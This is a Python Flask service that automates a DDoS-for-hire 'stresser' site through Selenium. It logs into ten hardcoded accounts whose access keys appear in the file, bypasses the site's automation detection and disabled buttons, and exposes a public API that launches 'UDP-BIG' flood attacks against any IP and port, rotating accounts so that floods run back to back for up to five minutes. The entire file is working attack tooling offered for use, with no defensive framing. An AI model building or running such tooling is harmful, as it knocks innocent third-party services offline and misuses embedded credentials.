from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys

app = Flask(__name__)

# ============ 10 RETROSTRESS ACCOUNTS ============
BASE_URL = "https://retrostress.net"

ACCOUNTS = [
    {"username": "account1", "access_key": "5913fbaf604d4bb69ff178f3b23f34e2b21a58cccd7d4bd4ac15efdab8e7f654"},
    {"username": "account2", "access_key": "99f50555d85a450ea97a1b47d3c38cddee01b20298a546799329cb687475d3eb"},
    {"username": "account3", "access_key": "e444fe7bf68f4321ad2fddbe39b66dd9031f05a96e9e42bca46b6ca0cbbab322"},
    {"username": "account4", "access_key": "e8cc56eea74341ebbc8824e80f8a116e31023a9660594cea829cd67e2db5643e"},
    {"username": "account5", "access_key": "77ac43b99de64dd383ae598b4c3e48bc7ff29cef1d14409d96a96ba0fc08ec2d"},
    {"username": "account6", "access_key": "e793759eaa0a4301818990d88decfb1fabb323ba321b403188d3b02a7aa19c06"},
    {"username": "account7", "access_key": "2943c713ccd54601a6b7bdcddf14bc55548891642bb84bd89b5b367f553a6b5c"},
    {"username": "account8", "access_key": "96e18f76aedd432187ac1e6c7e2157fac44b74acfc8743dd8c64c1eb1cbbd78e"},
    {"username": "account9", "access_key": "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119"},
    {"username": "account10", "access_key": "2f8788691aa5448a888bb5205e3cd6ae8178e09b33c44a38a6352ddefca9b9e2"},
]

# Configuration
SLOT_DURATION = 30
MAX_USER_TIME = 300

class RetroSlot:
    def __init__(self, slot_id, account):
        self.slot_id = slot_id
        self.account = account
        self.driver = None
        self.wait = None
        self.is_busy = False
        self.current_user = None
        self.user_time_left = 0
        
    def setup_browser(self):
        chrome_options = Options()
        chrome_options.add_argument("--headless=new")
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--window-size=1920,1080")
        chrome_options.add_argument("--disable-blink-features=AutomationControlled")
        chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
        chrome_options.add_argument("--disable-gpu")
        chrome_options.add_argument("--disable-dev-shm-usage")
        
        service = Service(ChromeDriverManager().install())
        return webdriver.Chrome(service=service, options=chrome_options)
    
    def clear_field(self, element):
        element.click()
        element.send_keys(Keys.CONTROL + "a")
        element.send_keys(Keys.BACKSPACE)
        time.sleep(0.1)
    
    def login(self):
        try:
            print(f"[→] Slot {self.slot_id}: Logging in {self.account['username']}...")
            self.driver = self.setup_browser()
            self.wait = WebDriverWait(self.driver, 20)
            
            self.driver.get(f"{BASE_URL}/auth")
            time.sleep(2)
            
            key_input = self.wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
            key_input.send_keys(self.account["access_key"])
            time.sleep(0.5)
            
            login_btn = self.driver.find_element(By.ID, "loginSubmitBtn")
            login_btn.click()
            time.sleep(4)
            
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(2)
            
            print(f"[✓] Slot {self.slot_id}: {self.account['username']} ready")
            return True
            
        except Exception as e:
            print(f"[✗] Slot {self.slot_id}: Login failed")
            return False
    
    def launch_attack(self, target_ip, target_port, duration):
        try:
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(1)
            
            # Remove overlays
            self.driver.execute_script("""
                var overlays = document.querySelectorAll('.mud-overlay');
                overlays.forEach(el => el.remove());
            """)
            time.sleep(0.3)
            
            # Fill IP
            ip_input = self.driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
            self.clear_field(ip_input)
            ip_input.send_keys(target_ip)
            
            # Fill Port
            port_input = self.driver.find_element(By.CSS_SELECTOR, "input[type='number']")
            self.clear_field(port_input)
            port_input.send_keys(str(target_port))
            time.sleep(0.2)
            
            # Select UDP
            udp_btns = self.driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP')]")
            for btn in udp_btns:
                if "UDP" in btn.text:
                    self.driver.execute_script("arguments[0].click();", btn)
                    break
            time.sleep(0.2)
            
            # Select method
            method_inputs = self.driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
            if method_inputs:
                self.clear_field(method_inputs[0])
                method_inputs[0].send_keys("UDP-BIG")
                time.sleep(0.2)
                method_inputs[0].send_keys(Keys.ENTER)
            time.sleep(0.2)
            
            # Set duration
            duration_inputs = self.driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
            if len(duration_inputs) > 1:
                self.clear_field(duration_inputs[1])
                duration_inputs[1].send_keys(str(duration))
            time.sleep(0.3)
            
            # Click execute
            execute_btn = self.driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
            self.driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
            time.sleep(0.2)
            self.driver.execute_script("arguments[0].click();", execute_btn)
            
            print(f"[✓] Slot {self.slot_id}: Attack sent ({duration}s)")
            return True
            
        except Exception as e:
            print(f"[✗] Slot {self.slot_id}: Attack failed")
            return False
    
    def run_user(self, target_ip, target_port, user_id, total_time):
        self.is_busy = True
        self.current_user = user_id
        remaining = total_time
        
        print(f"[→] Slot {self.slot_id}: User {user_id} started - {remaining}s total")
        
        while remaining > 0:
            attack_time = min(SLOT_DURATION, remaining)
            
            if self.launch_attack(target_ip, target_port, attack_time):
                remaining -= attack_time
                self.user_time_left = remaining
                print(f"[✓] Slot {self.slot_id}: User {user_id} - {remaining}s remaining")
                
                if remaining > 0:
                    continue  # NO DELAY
            else:
                break
        
        print(f"[✓] Slot {self.slot_id}: User {user_id} COMPLETED!")
        self.is_busy = False
        self.current_user = None
        self.user_time_left = 0

class SlotManager:
    def __init__(self, accounts):
        self.slots = []
        self.user_queue = []
        self.user_counter = 0
        self.lock = threading.Lock()
        
        print(f"\n[*] Initializing {len(accounts)} slots...")
        
        for i, account in enumerate(accounts):
            slot = RetroSlot(i + 1, account)
            if slot.login():
                self.slots.append(slot)
                print(f"[✓] Slot {i+1} ready")
            else:
                print(f"[✗] Slot {i+1} failed")
            time.sleep(0.5)
        
        print(f"\n[✓] {len(self.slots)}/10 slots ready!")
    
    def add_attack(self, target_ip, target_port, duration):
        with self.lock:
            self.user_counter += 1
            user_id = self.user_counter
            
            # Try to find free slot
            for slot in self.slots:
                if not slot.is_busy:
                    thread = threading.Thread(
                        target=slot.run_user,
                        args=(target_ip, target_port, user_id, min(duration, MAX_USER_TIME))
                    )
                    thread.daemon = True
                    thread.start()
                    
                    print(f"\n[⚡] User {user_id} assigned to Slot {slot.slot_id}")
                    return user_id, slot.slot_id
            
            # Queue if no free slots
            self.user_queue.append({
                "id": user_id,
                "ip": target_ip,
                "port": target_port,
                "duration": min(duration, MAX_USER_TIME)
            })
            print(f"\n[+] User {user_id} queued")
            return user_id, None
    
    def assign_queued(self):
        while True:
            with self.lock:
                for slot in self.slots:
                    if not slot.is_busy and self.user_queue:
                        task = self.user_queue.pop(0)
                        thread = threading.Thread(
                            target=slot.run_user,
                            args=(task["ip"], task["port"], task["id"], task["duration"])
                        )
                        thread.daemon = True
                        thread.start()
                        print(f"\n[→] Queued User {task['id']} assigned to Slot {slot.slot_id}")
            time.sleep(1)
    
    def get_status(self):
        active = []
        for slot in self.slots:
            active.append({
                "slot": slot.slot_id,
                "username": slot.account["username"],
                "busy": slot.is_busy,
                "current_user": slot.current_user,
                "time_left": slot.user_time_left
            })
        
        return {
            "total_slots": len(self.slots),
            "busy_slots": sum(1 for s in self.slots if s.is_busy),
            "free_slots": sum(1 for s in self.slots if not s.is_busy),
            "queue_size": len(self.user_queue),
            "active_slots": active,
            "users_served": self.user_counter
        }

manager = None

def background_assigner():
    while True:
        if manager:
            manager.assign_queued()
        time.sleep(1)

# ============ API ENDPOINTS ============

# Support BOTH endpoints for compatibility
@app.route('/api', methods=['GET'])
@app.route('/api/attack', methods=['GET'])
def attack():
    ip = request.args.get('ip')
    port = request.args.get('port')
    duration = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required", "example": "/api?ip=1.2.3.4&port=80&time=60"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not duration:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        duration = int(duration)
        port = int(port)
        if duration > MAX_USER_TIME:
            duration = MAX_USER_TIME
        if duration < SLOT_DURATION:
            duration = SLOT_DURATION
    except:
        return jsonify({"status": "error", "message": "Port and time must be numbers"}), 400
    
    user_id, slot_id = manager.add_attack(ip, port, duration)
    
    return jsonify({
        "status": "success",
        "user_id": user_id,
        "slot_id": slot_id if slot_id else "queued",
        "message": f"Attack added - User {user_id}" + (f" on Slot {slot_id}" if slot_id else " in queue"),
        "target": f"{ip}:{port}",
        "duration": duration,
        "slot_duration": SLOT_DURATION
    })

@app.route('/api/status', methods=['GET'])
def status():
    if manager:
        return jsonify(manager.get_status())
    return jsonify({"error": "System not ready"})

@app.route('/api/slots', methods=['GET'])
def slots():
    if not manager:
        return jsonify({"error": "System not ready"})
    
    slots_info = []
    for slot in manager.slots:
        slots_info.append({
            "slot": slot.slot_id,
            "username": slot.account["username"],
            "busy": slot.is_busy,
            "current_user": slot.current_user,
            "time_left": slot.user_time_left
        })
    return jsonify({"slots": slots_info, "total": len(slots_info)})

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "slots": len(manager.slots) if manager else 0,
        "slot_duration": SLOT_DURATION,
        "max_user_time": MAX_USER_TIME
    })

@app.route('/', methods=['GET'])
def home():
    return jsonify({
        "name": "10-Account RetroStress API",
        "endpoints": {
            "attack": "/api?ip=X&port=Y&time=Z",
            "status": "/api/status",
            "slots": "/api/slots",
            "health": "/health"
        },
        "example": "/api?ip=1.2.3.4&port=80&time=300"
    })

if __name__ == "__main__":
    print("="*60)
    print("10-ACCOUNT NO-DELAY ROTATION SYSTEM")
    print("="*60)
    print(f"Slot Duration: {SLOT_DURATION} seconds")
    print(f"Max per User: {MAX_USER_TIME} seconds")
    print(f"Total Slots: {len(ACCOUNTS)}")
    print("="*60)
    
    manager = SlotManager(ACCOUNTS)
    
    if len(manager.slots) == 0:
        print("\n[-] No slots initialized!")
        sys.exit(1)
    
    assigner_thread = threading.Thread(target=background_assigner, daemon=True)
    assigner_thread.start()
    
    print("\n[⚡] SYSTEM READY - NO DELAY MODE")
    print("\n📡 API Endpoints (BOTH WORK):")
    print("   GET /api?ip=X&port=Y&time=Z")
    print("   GET /api/attack?ip=X&port=Y&time=Z")
    print("   GET /api/status")
    print("   GET /api/slots")
    print("   GET /health")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)